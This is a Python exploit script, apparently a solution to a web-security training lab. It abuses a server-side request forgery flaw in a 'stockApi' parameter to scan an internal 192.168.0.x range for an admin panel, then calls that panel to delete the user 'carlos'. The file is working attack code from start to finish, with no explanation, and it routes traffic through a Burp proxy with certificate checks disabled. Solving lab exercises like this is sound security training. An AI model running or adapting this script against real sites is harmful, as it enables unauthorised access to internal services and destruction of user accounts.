import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def brute_url(s,url):
	for i in range(1,255):
		ip=f'http://192.168.0.{i}:8080/admin'
		data={'stockApi':ip}
		response=s.post(url+'/product/stock',data=data,verify=False,proxies=proxies)
		if "200" in str(response.status_code):
			print(f"[+] url found {ip}")
			break
	return ip

def delete_user_carlos(s,url):
	ip=brute_url(s,url)
	data={'stockApi':ip+'/delete?username=carlos'}
	r=s.post(url+'/product/stock',data=data,verify=False,proxies=proxies)
	data_admin={'stockApi':ip}
	res=s.post(url+'/product/stock',data=data_admin,verify=False,proxies=proxies)
	if "User deleted successfully" in res.text:
		print("[+] Carlos user deleted successfully")
	else:
		print("[-] SSRF request was not successful")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	delete_user_carlos(s,url)
